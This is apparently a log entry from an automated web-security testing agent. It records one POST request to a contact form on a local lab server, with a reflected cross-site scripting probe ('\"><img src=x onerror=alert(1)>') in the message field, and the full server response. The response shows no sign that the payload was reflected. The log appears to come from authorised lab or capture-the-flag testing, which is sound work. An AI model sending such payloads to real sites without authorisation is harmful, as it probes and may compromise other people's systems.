# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Call ID**: 3EOZMMxyfbpCmgZHdzxcDv4JzGu

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: <img
method: POST
post-params: name=test&email=test@test.com&message=\"><img src=x onerror=alert(1)>
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32812/contact.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32812/contact.php)
[info] request packet (340 bytes):
POST /contact.php HTTP/1.1
Host: 127.0.0.1:32812
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 89

name=test&email=test%40test.com&message=%5C%22%3E%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E
[info] remote 127.0.0.1:32812 is open
[info] dns: 172ns, connect: 197.06µs, server: 1.153598ms, total: 1.67084ms
[info] response: HTTP/1.1 200 OK (body size: 782)
[info] request packet [size:340] saved to /home/djx/yakit-projects/temp/http-request-2057861774.txt
[info] response packet [size:959] saved to /home/djx/yakit-projects/temp/http-response-2589889454.txt
[info] response packet (959 bytes):
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Fri, 29 May 2026 10:45:27 GMT
Content-Type: text/html; charset=UTF-8
Connection: keep-alive
X-Powered-By: PHP/7.4.33
Content-Length: 770

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Contact</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <div class="sidebar">
        <div class="logo">
            <img src="images/logo.png" width="120" height="100">
        </div>
        <ul>
            <li><a href="/home.php">Home</a></li>
            <li><a href="/about.php">About</a></li>
            <li><a href="/contact.php">Contact</a></li>
            <li><a href="/login.php">Login</a></li>
        </ul>
    </div>
    <div class="content">
        <h1>Contact Us</h1>
        <p>Thanks for contacting us, we will be in touch with you shortly.</p>    </div>
</body>
</html>


[info] searching keyword pattern: <img
[info] keyword match:
  17 | <body>
  18 |     <div class="sidebar">
  19 |         <div class="logo">
  20 >             <img src="images/logo.png" width="120" height="100">
                    ^~~~~                                              
  21 |         </div>
  22 |         <ul>
  23 |             <li><a href="/home.php">Home</a></li>

``````````

## STDERR

(empty)
